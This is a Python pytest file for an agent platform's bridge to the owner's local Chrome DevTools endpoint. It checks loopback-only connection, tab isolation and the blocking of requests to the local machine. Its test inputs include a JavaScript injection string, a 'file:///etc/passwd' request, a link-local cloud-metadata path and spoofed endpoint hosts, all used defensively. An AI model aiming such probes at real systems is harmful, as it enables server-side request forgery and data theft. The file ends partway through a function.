"""`host.browser.*` of the laptop bridge (ADR-904 section 4, stage S4b; `agent_platform.hostchrome`): the bridge reaches
only a developer protocol the owner opened on this computer's loopback, works in a tab of its own, answers with the page
after each action in the platform browser's tool shape and never reads more than the page's own script reads.

This file drives the bridge against two doubles: a fake protocol endpoint (`FakeChrome`, a WebSocket server on the
loopback that answers the calls the bridge makes and can fail each of them) and a fake `json/version` answer. The same
bridge against a real headless Chromium is in `test_hostchrome_isolation.py` and `test_hostchrome_actions.py`; the
three files share `conftest.py` and `support.py`, split because together they hold more than one platform shard may
(`SHARD_SECONDS` of `scripts/affected_tests.py`)."""

from __future__ import annotations

import base64
import contextlib
import json
import socket
import threading
import time
from pathlib import Path
from types import SimpleNamespace
from typing import Any, cast

import httpx
import pytest

from agent_platform import eventio, hostbridge, hostchrome, hostgate
from agent_platform.hostchrome import Unavailable
from agent_platform.state import Home
from tests.platform.tool.test_hostbridge import TASK, FakeAccount, fresh, view

from .support import BROWSER_PATH, LINK_LOCAL, NAMES, PRIVATE, FakeChrome, Json, Watch, operate, refused

LINK_LOCAL6 = "fe" + "80::1"
ENDLESS = 3600.0
"""Seconds of a wait that only the limit per test (`tests/platform/pytest.ini`) would end."""


def _version(status: int, body: Any) -> Any:
    return lambda url, **options: SimpleNamespace(status_code=status, json=lambda: body, url=url, options=options)


def test_the_bridge_connects_only_to_a_loopback_endpoint_the_owner_opened(user_home: Path) -> None:
    """The owner's switch on chrome://inspect writes `DevToolsActivePort` into the profile; a Chrome started with
    `--remote-debugging-port` is named with `PORT_ENV`. Either way only `127.0.0.1` of that port, never a redirect or
    an address the endpoint names."""
    with pytest.raises(Unavailable) as missing:
        hostchrome.endpoint({}, user_home)
    assert missing.value.reason == "no_browser"
    active = user_home / hostchrome.ACTIVE_PORT
    active.parent.mkdir(parents=True)
    for broken in ("", "9222\n", "port\n/devtools/browser/x\n", "0\n/devtools/browser/x\n", "9222\n/json/version\n"):
        active.write_text(broken)
        with pytest.raises(Unavailable):
            hostchrome.endpoint({}, user_home)
    active.write_bytes(b"\xff\xfe")
    with pytest.raises(Unavailable):
        hostchrome.endpoint({}, user_home)
    active.write_text(f"9222\n{BROWSER_PATH}\n")
    assert hostchrome.endpoint({}, user_home) == f"ws://127.0.0.1:9222{BROWSER_PATH}"
    asked: list[Any] = []

    def get(url: str, **options: Any) -> Any:
        asked.append((url, options))
        return SimpleNamespace(
            status_code=200, json=lambda: {"webSocketDebuggerUrl": f"ws://127.0.0.1:9333{BROWSER_PATH}"}
        )

    environ = {hostchrome.PORT_ENV: "9333"}
    assert hostchrome.endpoint(environ, user_home, get) == f"ws://127.0.0.1:9333{BROWSER_PATH}"
    options = {"timeout": 3.0, "follow_redirects": False, "trust_env": False}
    assert asked == [("http://127.0.0.1:9333/json/version", options)]
    for port in ("x", "0", "65536", "-1"):
        with pytest.raises(Unavailable):
            hostchrome.endpoint({hostchrome.PORT_ENV: port}, user_home, get)
    for answer in (
        _version(404, {}),
        _version(200, ["not an object"]),
        _version(200, {"webSocketDebuggerUrl": 5}),
        _version(200, {"webSocketDebuggerUrl": f"ws://devtools.example:9333{BROWSER_PATH}"}),
        _version(200, {"webSocketDebuggerUrl": f"ws://127.0.0.1:93330{BROWSER_PATH}"}),
        _version(200, {"webSocketDebuggerUrl": f"ws://127.0.0.1:9333.evil.example{BROWSER_PATH}"}),
        _version(200, {"webSocketDebuggerUrl": "ws://127.0.0.1:9333/devtools/page/x"}),
    ):
        with pytest.raises(Unavailable):
            hostchrome.endpoint(environ, user_home, answer)

    def unreachable(url: str, **options: Any) -> Any:
        raise httpx.ConnectError("refused")

    def not_json(url: str, **options: Any) -> Any:
        return SimpleNamespace(status_code=200, json=lambda: json.loads("<html>"))

    for get_failing in (unreachable, not_json):
        with pytest.raises(Unavailable):
            hostchrome.endpoint(environ, user_home, get_failing)


def test_no_browser_listening_is_no_browser(home: Home, user_home: Path) -> None:
    active = user_home / hostchrome.ACTIVE_PORT
    active.parent.mkdir(parents=True)
    with contextlib.closing(socket.socket()) as probe:
        probe.bind(("127.0.0.1", 0))
        port = probe.getsockname()[1]
    active.write_text(f"{port}\n{BROWSER_PATH}\n")  # nobody listens there
    assert refused(home, user_home, "host.browser.snapshot", {}) == "no_browser"


def test_the_bridge_works_in_a_tab_of_its_own_and_keeps_it(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    first = operate(home, user_home, "host.browser.snapshot", {})
    assert first == {
        "ok": True,
        "url": "https://example.com/",
        "title": "Example",
        "snapshot": '- link "More" [ref=e1]',
        "truncated": False,
    }
    created = [call for call in chrome.calls if call["method"] == "Target.createTarget"]
    assert [call["params"] for call in created] == [hostchrome.NEW_TAB]
    assert json.loads((home.path / hostchrome.TAB_FILE).read_text()) == {"target": "T1"}
    # the owner's tab is never attached or driven
    attached = [call["params"]["targetId"] for call in chrome.calls if call["method"] == "Target.attachToTarget"]
    assert attached == ["T1"]
    assert all(call.get("sessionId") in (None, "S-T1") for call in chrome.calls)
    operate(home, user_home, "host.browser.snapshot", {})
    assert chrome.methods().count("Target.createTarget") == 1  # kept
    # the kept tab closed by the owner, or a record that does not read: a new one
    chrome.targets = [target for target in chrome.targets if target["targetId"] != "T1"]
    operate(home, user_home, "host.browser.snapshot", {})
    assert chrome.methods().count("Target.createTarget") == 2
    for broken in ("{", '["T9"]', '{"target": 5}'):
        (home.path / hostchrome.TAB_FILE).write_text(broken)
        operate(home, user_home, "host.browser.snapshot", {})
    assert chrome.methods().count("Target.createTarget") == 5
    # the protocol domains the bridge uses: never Storage (cookies), Browser only for its downloads (no passwords)
    used = set(chrome.methods())
    domains = {"Target", "Page", "Runtime", "Input", "Fetch", "Network", "ServiceWorker", "Browser", "Emulation"}
    assert {method.split(".")[0] for method in used} <= domains
    assert {method for method in used if method.startswith("Browser.")} == {"Browser.setDownloadBehavior"}
    # Emulation: only to have the tab count as shown while an operation's session lasts (defect P)
    assert {method for method in used if method.startswith("Emulation.")} == {"Emulation.setFocusEmulationEnabled"}
    # Network: its events and the bypass of the site's service workers; ServiceWorker: its events (and unregister)
    assert {method for method in used if method.startswith("Network.")} == {
        "Network.enable",
        "Network.setBypassServiceWorker",
    }
    assert {method for method in used if method.startswith("ServiceWorker.")} == {"ServiceWorker.enable"}


def test_navigate_waits_for_the_page_and_answers_it(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    found = operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})
    assert (found["ok"], found["snapshot"]) == (True, '- link "More" [ref=e1]')
    navigate = next(call for call in chrome.calls if call["method"] == "Page.navigate")
    assert (navigate["params"], navigate["sessionId"]) == ({"url": "https://example.com/"}, "S-T1")
    assert chrome.methods().index("Page.enable") < chrome.methods().index("Page.navigate")
    chrome.loaded = [hostchrome.INTERACTIVE]  # the document is ready, its pictures still load
    quick = operate(
        home, user_home, "host.browser.navigate", {"url": "https://example.com/", "wait_until": "domcontentloaded"}
    )
    assert quick["ok"] is True
    chrome.navigated = {"frameId": "F", "errorText": "net::ERR_NAME_NOT_RESOLVED"}
    failed = operate(home, user_home, "host.browser.navigate", {"url": "https://nowhere.invalid/", "snapshot": False})
    assert failed == {
        "ok": False,
        "error": "the page did not open: net::ERR_NAME_NOT_RESOLVED",
        "url": "https://example.com/",
        "title": "Example",
        "snapshot": None,
        "truncated": False,
    }


def test_a_page_that_never_loads_ends_at_the_operations_time_and_off_ends_it_at_once(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    chrome.loaded = [hostchrome.INTERACTIVE]  # never loaded
    monkeypatch.setattr(hostchrome, "OPERATION_SECONDS", 0.3)
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}) == "failed"
    monkeypatch.setattr(hostchrome, "OPERATION_SECONDS", 60.0)
    watch = Watch(after=4)
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}, watch=watch) == "off"
    # the browser ends the connection while the bridge waits for the page
    chrome.loaded = ["CLOSE"]
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}) == "failed"
    # switched off before anything starts: no connection at all
    before = len(chrome.calls)
    assert refused(home, user_home, "host.browser.snapshot", {}, watch=Watch(after=0)) == "off"
    assert len(chrome.calls) == before


def test_click_presses_the_middle_of_the_target(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    found = operate(home, user_home, "host.browser.click", {"target": "e1", "snapshot": False})
    assert found["ok"] is True
    mouse = [call["params"] for call in chrome.calls if call["method"] == "Input.dispatchMouseEvent"]
    assert [(event["type"], event["x"], event["y"], event["button"]) for event in mouse] == [
        ("mouseMoved", 10.0, 20.5, "none"),
        ("mousePressed", 10.0, 20.5, "left"),
        ("mouseReleased", 10.0, 20.5, "left"),
    ]
    locate = next(call for call in chrome.calls if hostchrome.REFS in call["params"].get("expression", ""))
    assert '("e1", false, true, false)' in locate["params"]["expression"]  # the target as JSON, never as code
    for located, error in (
        (None, "no element of that target on the page: take a new snapshot"),
        ({"x": "1", "y": 2}, "no element of that target on the page: take a new snapshot"),
        ({"error": "selector"}, "the target is no ref of the last snapshot and no valid CSS selector"),
        ({"x": 1, "y": 1, "covered": True}, hostchrome.COVERED),  # another element at the click's point
        ({"x": 1, "y": 1}, hostchrome.COVERED),  # not known to be free
    ):
        chrome.located = located
        assert operate(home, user_home, "host.browser.click", {"target": "e9"})["error"] == error
    chrome.located = {"x": 1, "y": 1, "covered": False}
    injected = '"); alert(1); ("'
    operate(home, user_home, "host.browser.click", {"target": injected})
    expressions = [call["params"]["expression"] for call in chrome.calls if call["method"] == "Runtime.evaluate"]
    # the target as JSON in the guard right before the press, before its end, the page's read and the closing of peers
    assert json.dumps(injected) in expressions[-5]
    assert expressions[-1] == hostchrome.CLOSE_PEERS_JS


def _located(chrome: FakeChrome) -> str:
    """The first expression that located a target (it comes before the snapshot)."""
    return str(
        next(
            call["params"]["expression"]
            for call in chrome.calls
            if hostchrome.REFS in call["params"].get("expression", "")
        )
    )


def test_type_inserts_the_text_and_may_submit(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    operate(home, user_home, "host.browser.type", {"target": "e2", "text": "hello", "submit": True})
    assert [call["params"] for call in chrome.calls if call["method"] == "Input.insertText"] == [{"text": "hello"}]
    keys = [call["params"] for call in chrome.calls if call["method"] == "Input.dispatchKeyEvent"]
    assert [(key["type"], key["key"]) for key in keys] == [("keyDown", "Enter"), ("keyUp", "Enter")]
    assert '("e2", true, true, false)' in _located(chrome)  # focused and cleared
    chrome.calls.clear()
    operate(home, user_home, "host.browser.type", {"target": "e2", "text": "more", "clear": False})
    assert "Input.dispatchKeyEvent" not in chrome.methods()
    assert '("e2", true, false, false)' in _located(chrome)
    chrome.located = None
    chrome.calls.clear()
    missing = operate(home, user_home, "host.browser.type", {"target": "e7", "text": "x"})
    assert (missing["ok"], "Input.insertText" in chrome.methods()) == (False, False)


def test_evaluate_answers_the_value_as_json_text_and_a_throw_as_a_failed_action(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    found = operate(home, user_home, "host.browser.evaluate", {"expression": "1 + 2", "snapshot": False})
    assert (found["value"], found["truncated"]) == ("3", False)
    call = next(call for call in chrome.calls if call["params"].get("expression") == "1 + 2")
    # no user gesture: the expression opens no popup (Review 1 of #1044 at c68142f, defect 2)
    assert call["params"] == {"expression": "1 + 2", "returnByValue": True, "awaitPromise": True}
    chrome.evaluated = {"result": {"type": "string", "value": "x" * (hostchrome.MAX_VALUE + 10)}}
    long = operate(home, user_home, "host.browser.evaluate", {"expression": "big()"})
    assert (len(long["value"]), long["truncated"]) == (hostchrome.MAX_VALUE, True)
    chrome.evaluated = {"result": {"type": "undefined"}}
    assert operate(home, user_home, "host.browser.evaluate", {"expression": "void 0"})["value"] == "null"
    for details, error in (
        ({"text": "Uncaught", "exception": {"description": "Error: boom\n    at <anonymous>:1:7"}}, "Error: boom"),
        ({"text": "Uncaught"}, "Uncaught"),
        ({}, "the expression threw"),
    ):
        chrome.evaluated = {"result": {}, "exceptionDetails": details}
        failed = operate(home, user_home, "host.browser.evaluate", {"expression": "boom()"})
        assert (failed["ok"], failed["error"].split("\n")[0]) == (False, error)


def test_a_picture_is_bounded(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    found = operate(home, user_home, "host.browser.screenshot", {})
    assert (found["image"], found["snapshot"]) == ({"format": "png", "data": "iVBORw0KGgo="}, None)
    shot = next(call for call in chrome.calls if call["method"] == "Page.captureScreenshot")
    assert shot["params"] == {"format": "png", "captureBeyondViewport": False}
    big = "A" * (hostchrome.MAX_IMAGE + 4)
    chrome.images = [big, big, "/9j/4AAQ"]
    found = operate(home, user_home, "host.browser.screenshot", {"full_page": True, "snapshot": True})
    assert found["image"] == {"format": "jpeg", "data": "/9j/4AAQ"}
    assert found["snapshot"] == '- link "More" [ref=e1]'
    tried = [call["params"] for call in chrome.calls if call["method"] == "Page.captureScreenshot"][-3:]
    assert tried == [
        {"format": "png", "captureBeyondViewport": True},
        {"format": "jpeg", "quality": 80, "captureBeyondViewport": True},
        {"format": "jpeg", "quality": 50, "captureBeyondViewport": True},
    ]
    chrome.images = [big] * 4
    too_large = operate(home, user_home, "host.browser.screenshot", {"full_page": True})
    assert (too_large["ok"], "image" in too_large) == (False, False)
    chrome.images = []  # a browser that answers no picture
    assert operate(home, user_home, "host.browser.screenshot", {})["ok"] is False


def test_an_odd_page_answer_is_an_empty_page_and_an_odd_snapshot_is_empty(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    chrome.page = "not a pair"  # type: ignore[assignment]
    chrome.snapshot = "not an object"
    assert operate(home, user_home, "host.browser.snapshot", {}) == {
        "ok": True,
        "url": "",
        "title": "",
        "snapshot": "",
        "truncated": False,
    }
    chrome.page = ["u" * (hostchrome.MAX_URL + 5), "t" * (hostchrome.MAX_TITLE + 5)]
    chrome.snapshot = {"text": "s" * (hostchrome.MAX_SNAPSHOT + 5), "truncated": True}
    found = operate(home, user_home, "host.browser.snapshot", {})
    assert [len(found[name]) for name in ("url", "title", "snapshot")] == [
        hostchrome.MAX_URL,
        hostchrome.MAX_TITLE,
        hostchrome.MAX_SNAPSHOT,
    ]
    assert found["truncated"] is True


def test_a_browser_that_refuses_hangs_or_drops_the_connection_fails_the_operation(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    chrome.errors["Page.navigate"] = {"code": -32000, "message": "Cannot navigate to invalid URL"}
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}) == "failed"
    chrome.errors = {"Runtime.evaluate": {"code": -32000}}
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    chrome.errors = {}
    # the bridge's own expression threw: nothing of the page is trusted
    chrome.page = None  # type: ignore[assignment]
    original = chrome.evaluate
    chrome.evaluate = lambda expression: {"exceptionDetails": {"text": "x"}}  # type: ignore[method-assign]
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    chrome.evaluate = original  # type: ignore[method-assign]
    monkeypatch.setattr(hostchrome, "CALL_SECONDS", 0.2)
    chrome.hang = {"Target.getTargets"}
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    chrome.hang = set()
    chrome.close = {"Target.attachToTarget"}
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"


class TimedWatch:
    """The off watch, off from `at` seconds after its start on (the owner's `host off` while a call waits)."""

    def __init__(self, at: float) -> None:
        self.at = time.monotonic() + at

    def off(self, *, now: bool = False) -> bool:
        return time.monotonic() >= self.at


def test_off_ends_a_call_that_waits_at_once_and_closes_the_tab(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The off switch is looked at while a call waits for the browser's answer, not only between calls; the bridge's tab
    is closed after off, so nothing started in it keeps running (Review 1 of #1044 at ff31704, defect 1). Neither the
    call nor the operation ends by its own time here (`ENDLESS`)."""
    monkeypatch.setattr(hostchrome, "STEP", 0.05)
    monkeypatch.setattr(hostchrome, "CALL_SECONDS", ENDLESS)
    monkeypatch.setattr(hostchrome, "OPERATION_SECONDS", ENDLESS)
    chrome.hang = {"Runtime.evaluate"}
    assert refused(home, user_home, "host.browser.evaluate", {"expression": "1"}, watch=TimedWatch(0.3)) == "off"
    closed = [call["params"] for call in chrome.calls if call["method"] == "Target.closeTarget"]
    assert closed == [{"targetId": "T1"}]
    assert not (home.path / hostchrome.TAB_FILE).exists()
    # the next operation opens a new tab of its own
    chrome.hang = set()
    operate(home, user_home, "host.browser.snapshot", {})
    assert json.loads((home.path / hostchrome.TAB_FILE).read_text()) == {"target": "T2"}
    # off while the bridge waits between calls for the page's event: ended as well, and that tab closed
    chrome.loaded = [hostchrome.INTERACTIVE]
    navigate = {"url": "https://example.com/"}
    assert refused(home, user_home, "host.browser.navigate", navigate, watch=TimedWatch(0.3)) == "off"
    assert [call["params"] for call in chrome.calls if call["method"] == "Target.closeTarget"][-1] == {"targetId": "T2"}


def test_a_call_past_its_time_closes_the_tab_and_a_browser_that_does_not_close_it_ends_as_well(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(hostchrome, "CALL_SECONDS", 0.3)
    chrome.hang = {"Runtime.evaluate"}
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    assert [call["params"] for call in chrome.calls if call["method"] == "Target.closeTarget"] == [{"targetId": "T1"}]
    # the browser hangs on closing as well, or refuses it: the operation still ends, by the closing's own time
    # alone, since a call may take `ENDLESS`
    monkeypatch.setattr(hostchrome, "CLOSE_SECONDS", 0.3)
    monkeypatch.setattr(hostchrome, "OPERATION_SECONDS", 1.0)
    monkeypatch.setattr(hostchrome, "CALL_SECONDS", ENDLESS)
    for failure in ("hang", "errors"):
        chrome.hang = {"Runtime.evaluate", "Target.closeTarget"} if failure == "hang" else {"Runtime.evaluate"}
        chrome.errors = {"Target.closeTarget": {"code": -32602, "message": "No target with given id"}}
        assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
        assert not (home.path / hostchrome.TAB_FILE).exists()
    # stopped before the bridge kept any tab: nothing to close
    before = chrome.methods().count("Target.closeTarget")
    chrome.hang = {"Target.getTargets"}
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    assert chrome.methods().count("Target.closeTarget") == before


def test_the_endpoints_port_is_refused_on_any_host_and_the_browser_fails_such_requests(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 1 of #1044 at c68142f, defect 1: a `navigate` to the endpoint's port is never sent, whatever the host; the
    tab's requests to it or to a loopback host are failed by the browser while the operation runs (`Fetch`), also
    those a redirect or the page's own script makes."""
    url = f"http://devtools.example:{chrome.port}/json/list"
    found = operate(home, user_home, "host.browser.navigate", {"url": url, "snapshot": False})
    assert (found["ok"], found["error"]) == (False, hostchrome.REFUSED_ADDRESS)
    assert _navigated(chrome) == [hostchrome.BLANK]  # only the bridge's empty page at the end
    enabled = next(call for call in chrome.calls if call["method"] == "Fetch.enable")
    assert (enabled["params"], enabled["sessionId"]) == ({"patterns": hostchrome.PATTERNS}, "S-T1")
    # every request is paused: the bridge fails those that reach this computer (the endpoint's port on any host, a
    # host of this computer, a name that resolves to one or not at all, no web address) and continues the others
    chrome.paused = [
        f"http://127.0.0.1:{chrome.port}/json/list",
        f"https://cdn.example:{chrome.port}/a.js",
        "http://probe.test:8080/admin",
        "http://probe6.test/",
        "http://here.example/",
        "http://linklocal.test/latest/meta-data",
        "http://nowhere.invalid/",
        "file:///etc/passwd",
        "http://[::1",
        "https://example.com/style.css",
        "https://cdn.example/a.js",
        "wss://example.com/socket",
    ]
    chrome.loaded = ["PAUSED", "PAUSED-ODD", hostchrome.INTERACTIVE, hostchrome.LOADED]
    assert operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})["ok"] is True
    answered = [call for call in chrome.calls if call["method"] in ("Fetch.failRequest", "Fetch.continueRequest")]
    assert [(call["method"].split(".")[1], call["params"]["requestId"]) for call in answered] == [
        *[("failRequest", f"R{number}") for number in range(9)],
        ("continueRequest", "R9"),
        ("continueRequest", "R10"),
        ("continueRequest", "R11"),
        # paused by the browser's own session for a frame that is not the tab's: the owner's, let go of untouched
        ("continueRequest", "RL"),
        ("failRequest", None),
    ]
    assert all(call["params"].get("errorReason", "BlockedByClient") == "BlockedByClient" for call in answered)
    assert [call.get("sessionId") for call in answered][-3:] == ["S-T1", None, "S-T1"]
    assert all(call["id"] > hostchrome.FAILED_REQUEST for call in answered)


@pytest.mark.parametrize(
    ("host", "local"),
    [
        ("localhost", True),
        ("Localhost.", True),
        ("a.b.localhost", True),
        ("", True),
        ("127.0.0.1", True),
        ("127.255.0.9", True),
        ("127.1", True),
        ("0x7f.1", True),
        ("2130706433", True),
        ("0", True),
        ("0.0.0.0", True),
        ("[::1]", True),
        ("::", True),
        ("::ffff:127.0.0.1", True),
        ("example.com", False),
        ("localhost.example.com", False),
        (PRIVATE, False),
        ("::ffff:" + PRIVATE, False),
        ("2001:db8::1", False),
    ],
)
def test_the_hosts_of_this_computer(host: str, local: bool, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(hostchrome, "own_addresses", lambda: frozenset({"192.0.2.7", "2001:db8::7"}))
    assert hostchrome.local_host(host) is local


@pytest.mark.parametrize(
    ("address", "local"),
    [
        (LINK_LOCAL, True),  # link-local: the metadata service of a cloud machine
        (LINK_LOCAL6 + "%en0", True),
        (f"[{LINK_LOCAL6}]", True),
        ("192.0.2.7", True),  # this computer's own address
        ("2001:db8::7", True),
        ("::ffff:192.0.2.7", True),
        ("not an address", True),
        ("203.0.113.34", False),
        ("2606:2800:220:1::1", False),
    ],
)
def test_the_addresses_of_this_computer(address: str, local: bool, monkeypatch: pytest.MonkeyPatch) -> None:
    """Review 1 pass 2 of #1044 at eb18f64, defect B: loopback, unspecified, link-local and the computer's own
    addresses are this computer."""
    monkeypatch.setattr(hostchrome, "own_addresses", lambda: frozenset({"192.0.2.7", "2001:db8::7"}))
    assert hostchrome.local_address(address) is local


def test_own_addresses_and_names_are_found_on_this_computer(monkeypatch: pytest.MonkeyPatch) -> None:
    """The real lookups (no test resolver): `localhost` resolves to the loopback, a name that does not resolve to none;
    this computer's own addresses are kept `OWN_SECONDS` and found again after that."""
    assert "127.0.0.1" in hostchrome.resolve("localhost")
    assert hostchrome.resolve("nowhere.invalid") == []
    assert hostchrome.resolve("a" * 300) == []  # a name the resolver refuses
    monkeypatch.setitem(hostchrome._own, "at", -hostchrome.OWN_SECONDS)
    monkeypatch.setitem(hostchrome._own, "asking", None)
    assert hostchrome.find_own(5.0) is None
    found = hostchrome.own_addresses()
    assert found is not None
    assert all("%" not in address for address in found)
    assert hostchrome.own_addresses() == found  # kept
    assert hostchrome.find_own(0.0) is None  # known: nothing to wait for

    def failing(*args: Any, **options: Any) -> Any:
        raise OSError("no network")

    monkeypatch.setitem(hostchrome._own, "at", -hostchrome.OWN_SECONDS)
    monkeypatch.setattr(socket, "getaddrinfo", failing)
    monkeypatch.setattr(socket.socket, "connect", failing)
    assert hostchrome.find_own(5.0) is None
    assert hostchrome.own_addresses() == frozenset()


def test_an_operation_finds_the_own_addresses_before_it_pauses_anything_and_fails_without_them(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Review 1 pass 21 of #1044 at 0cb6abb: the first lookup of this computer's own addresses ran in place where the
    bridge reads the browser's messages, while the owner's requests were paused. Now an operation waits for it before
    it connects to the browser, at most `OWN_FIRST_SECONDS`; not found by then, the operation fails and nothing was
    paused. While the own addresses were never found every address counts as this computer (fail closed). Review 1
    pass 22 at b6b1699: a lookup that ends with any exception (here a `UnicodeError`) is recorded, the operation's
    result names it in its error, and the next operation starts a fresh lookup."""
    gate = threading.Event()
    ways: list[str] = ["raise", "nothing", "wait"]

    def finding() -> None:
        way = ways.pop(0) if ways else "find"
        if way == "raise":
            raise UnicodeError("label too long")
        if way == "wait":
            gate.wait(5)
        if way != "nothing":
            hostchrome._own.update(at=time.monotonic(), found=frozenset({"192.0.2.9"}))

    monkeypatch.setattr(hostchrome, "_find_own", finding)
    monkeypatch.setitem(hostchrome._own, "at", -hostchrome.OWN_SECONDS)
    monkeypatch.setitem(hostchrome._own, "asking", None)
    monkeypatch.setattr(hostchrome, "OWN_FIRST_SECONDS", 0.2)

    def failed(error: str) -> None:
        found = operate(home, user_home, "host.browser.snapshot", {})
        empty = {"url": "", "title": "", "snapshot": None, "truncated": False}
        assert found == {"ok": False, "error": hostchrome.UNFOUND % error, **empty}

    try:
        failed("UnicodeError")
        failed("the lookup found nothing")
        assert hostchrome.local_address("203.0.113.34") is True  # unknown: this computer, as far as the bridge knows
        failed("the lookup did not end in 0.2 s")
        assert chrome.calls == []  # never connected, nothing paused
        gate.set()
        hostchrome._own["asking"].join(5)
        assert hostchrome.local_address("203.0.113.34") is False
        assert operate(home, user_home, "host.browser.snapshot", {})["ok"] is True
    finally:
        gate.set()


def test_a_response_or_websocket_of_this_computer_ends_the_operation_and_closes_the_tab(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 1 pass 2 of #1044 at eb18f64, defect B: a name the browser resolved otherwise than the system (a
    response from an address of this computer although the request passed) or a WebSocket to this computer (which
    `Fetch` does not pause) ends the operation as `failed` and closes the tab."""
    response = {"url": "http://rebind.test/", "remoteIPAddress": "127.0.0.1", "remotePort": 8080}
    chrome.network = [{"method": "Network.responseReceived", "params": {"response": response}}]
    assert refused(home, user_home, "host.browser.navigate", {"url": "http://rebind.test/"}) == "failed"
    assert [call["params"] for call in chrome.calls if call["method"] == "Target.closeTarget"] == [{"targetId": "T1"}]
    assert not (home.path / hostchrome.TAB_FILE).exists()
    chrome.network = [{"method": "Network.webSocketCreated", "params": {"url": "ws://probe.test:9000/"}}]
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}) == "failed"
    # any WebSocket at all (Review 2 of #1044 at aab3c99, defect 2): the protocol names no address it connected to
    chrome.network = [{"method": "Network.webSocketCreated", "params": {"url": "wss://example.com/socket"}}]
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}) == "failed"
    # a response from elsewhere and one without an address (a cache) pass
    chrome.network = [
        {"method": "Network.responseReceived", "params": {"response": {"remoteIPAddress": "203.0.113.34"}}},
        {"method": "Network.responseReceived", "params": {"response": "odd"}},
        {"method": "Network.responseReceived", "params": {"response": {"remoteIPAddress": ""}}},
    ]
    assert operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})["ok"] is True
    # the tab refuses WebSockets and requests kept alive beyond the page before the page runs
    sources = [call["params"]["source"] for call in chrome.calls if "source" in call.get("params", {})]
    assert hostchrome.REFUSE_JS in sources


def test_an_exempt_address_of_this_computer_is_reached(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    """`EXEMPT` (empty in the agent tool; the real-browser tests' page server) lets one address and port through."""
    monkeypatch.setattr(hostchrome, "EXEMPT", frozenset({("127.0.0.1", 8080)}))
    browser = hostchrome.Browser(chrome.url, time.monotonic() + 5)
    try:
        assert browser.reaches_here("http://probe.test:8080/") is True  # a name never looked up: failed
        browser.lookup("http://probe.test/")
        assert browser.reaches_here("http://probe.test:8080/") is False
        assert browser.reaches_here("http://127.0.0.1:8080/") is False
        assert browser.reaches_here("http://probe.test:8081/") is True
        assert browser.reaches_here("http://localhost:8080/") is True
        response = {"url": "http://probe.test:8080/", "remoteIPAddress": "127.0.0.1", "remotePort": 8080}
        browser.event({"method": "Network.responseReceived", "params": {"response": response}})
        assert browser.violation is None
    finally:
        browser.close()


def test_the_tab_is_frozen_between_operations_and_its_requests_are_paused_before_it_is_read(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 1 pass 2 of #1044 at eb18f64, defect A and the reviewer's note on `tab`: after every operation the tab is
    frozen, so no code of its page runs until the next operation; that one pauses the tab's requests and watches its
    responses first, then wakes it, and only then reads its main frame's address; a frame tree that does not read is
    no address of this computer."""
    operate(home, user_home, "host.browser.snapshot", {})
    chrome.calls.clear()
    chrome.frames["T1"] = {"frameTree": "odd"}
    operate(home, user_home, "host.browser.snapshot", {})
    order = [
        (call["method"], call.get("params", {}).get("state"))
        for call in chrome.calls
        if call["method"] in ("Fetch.enable", "Network.enable", "Page.setWebLifecycleState", "Page.getFrameTree")
    ]
    assert order == [
        ("Fetch.enable", None),
        ("Fetch.enable", None),  # the browser's own session (`BROWSER_PATTERNS`)
        ("Network.enable", None),
        ("Page.setWebLifecycleState", "active"),
        ("Page.getFrameTree", None),
        ("Page.setWebLifecycleState", "frozen"),
    ]
    chrome.frames["T1"] = {"frameTree": {"frame": "odd"}}
    operate(home, user_home, "host.browser.snapshot", {})
    # a page of this computer by name: closed before anything runs, a new tab instead
    chrome.frames["T1"] = {"frameTree": {"frame": {"url": "http://probe.test:3000/"}}}
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert [call["params"] for call in chrome.calls if call["method"] == "Target.closeTarget"] == [{"targetId": "T1"}]
    assert json.loads((home.path / hostchrome.TAB_FILE).read_text()) == {"target": "T2"}
    # an operation stopped by off closes the tab instead of freezing it
    chrome.calls.clear()
    assert refused(home, user_home, "host.browser.snapshot", {}, watch=Watch(after=1)) == "off"
    assert "Page.setWebLifecycleState" not in [call["method"] for call in chrome.calls[-3:]]
    assert {"targetId": "T2"} in [call["params"] for call in chrome.calls if call["method"] == "Target.closeTarget"]


def test_the_bridge_closes_its_tab_and_popups_at_off_and_when_it_starts_or_stops(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
